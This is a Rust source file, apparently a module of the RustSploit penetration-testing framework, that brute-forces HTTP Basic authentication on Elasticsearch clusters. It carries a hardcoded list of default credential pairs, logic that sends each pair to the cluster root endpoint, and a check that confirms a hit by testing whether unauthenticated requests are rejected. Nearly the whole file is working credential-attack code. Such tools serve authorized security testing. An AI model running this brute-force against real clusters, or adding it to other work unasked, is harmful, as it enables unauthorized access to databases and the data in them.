//! Elasticsearch credential brute-force via HTTP Basic on the cluster root.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::sync::Arc;
use std::time::Duration;
use tokio::sync::Mutex;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_PORT: u16 = 9200;

const DEFAULTS: &[(&str, &str)] = &[
    ("elastic", "changeme"),
    ("elastic", "elastic"),
    ("elastic", "password"),
    ("kibana", "kibana"),
    ("admin", "admin"),
    ("admin", "password"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "Elasticsearch Bruteforce".to_string(),
        description: "Tests Elasticsearch HTTP Basic auth on the cluster root endpoint. \
             Single-target — scheduler does fan-out."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(9200),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    let cancel = ctx.cancel.clone();
    let baseline: Arc<Mutex<Option<bool>>> = Arc::new(Mutex::new(None));
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "elasticsearch",
            default_port: DEFAULT_PORT,
            source_module: "creds/generic/elasticsearch_bruteforce",
            defaults: DEFAULTS,
            password_only: false,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| {
            let cancel = cancel.clone();
            let baseline = baseline.clone();
            async move {
                if cancel.is_cancelled() {
                    return LoginResult::Error {
                        message: "cancelled".to_string(),
                        retryable: false,
                    };
                }
                probe(&host, port, &user, &pass, timeout, &baseline).await
            }
        },
    )
    .await
}

fn is_elasticsearch_root(body: &str) -> bool {
    serde_json::from_str::<serde_json::Value>(body).is_ok_and(|v| {
        v.get("cluster_name")
            .and_then(serde_json::Value::as_str)
            .is_some()
            && v.get("version").is_some()
    })
}

async fn probe(
    host: &str,
    port: u16,
    user: &str,
    pass: &str,
    timeout: Duration,
    baseline: &Mutex<Option<bool>>,
) -> LoginResult {
    let client = match crate::utils::build_http_client(timeout) {
        Ok(c) => c,
        Err(e) => {
            return LoginResult::Error {
                message: format!("http client: {e}"),
                retryable: false,
            };
        }
    };
    let scheme = crate::utils::exploit_helper::scheme_for(port);
    let url = format!(
        "{}/",
        crate::utils::sanitize::build_base_url(scheme, host, port)
    );
    let resp = client.get(&url).basic_auth(user, Some(pass)).send().await;
    let resp = match resp {
        Ok(r) => r,
        Err(e) => {
            return LoginResult::Error {
                message: format!("get: {e}"),
                retryable: e.is_timeout() || e.is_connect(),
            };
        }
    };
    let status = resp.status().as_u16();
    match status {
        200 => {
            let body =
                match crate::utils::network::read_http_body_text_capped(resp, 64 * 1024).await {
                    Ok(b) => b,
                    Err(e) => {
                        return LoginResult::Error {
                            message: format!("body: {e}"),
                            retryable: false,
                        };
                    }
                };
            if !is_elasticsearch_root(&body) {
                return LoginResult::AuthFailed;
            }

            // An Elasticsearch node with security DISABLED returns 200 to every
            // request and ignores the credentials, so a credentialed 200 alone is
            // not proof — without this guard every password is a false positive on
            // an open node. Confirm an UNauthenticated GET is rejected (401/403)
            // first, and cache the baseline result for the rest of this run.
            let cached = *baseline.lock().await;
            let enforces_auth = match cached {
                Some(v) => v,
                None => match client.get(&url).send().await {
                    Ok(r) => {
                        let protected = matches!(r.status().as_u16(), 401 | 403);
                        if !protected {
                            let addr = crate::utils::network::format_host_port(host, port);
                            tracing::debug!(
                                "elasticsearch {addr}: unauthenticated GET returned {} — node not secured, not a credential",
                                r.status()
                            );
                        }
                        *baseline.lock().await = Some(protected);
                        protected
                    }
                    Err(e) => {
                        return LoginResult::Error {
                            message: format!("baseline get: {e}"),
                            retryable: e.is_timeout() || e.is_connect(),
                        };
                    }
                },
            };
            if enforces_auth {
                LoginResult::Success
            } else {
                LoginResult::AuthFailed
            }
        }
        401 | 403 => LoginResult::AuthFailed,
        429 | 500..=599 => LoginResult::Error {
            message: format!("transient status {status}"),
            retryable: true,
        },
        other => LoginResult::Error {
            message: format!("unexpected status {other}"),
            retryable: false,
        },
    }
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/elasticsearch_bruteforce",
    native
);

#[cfg(test)]
mod tests {
    use super::is_elasticsearch_root;

    #[test]
    fn elasticsearch_root_detects_cluster_json() {
        let valid = is_elasticsearch_root(
            r#"{"name":"node-1","cluster_name":"es-cluster","version":{"number":"8.11.0"}}"#,
        );
        let html = is_elasticsearch_root(r#"<html><body>OK</body></html>"#);
        let generic_json = is_elasticsearch_root(r#"{"ok":true}"#);

        assert!(valid); // audit-allow: test
        assert!(!html); // audit-allow: test
        assert!(!generic_json); // audit-allow: test
    }
}
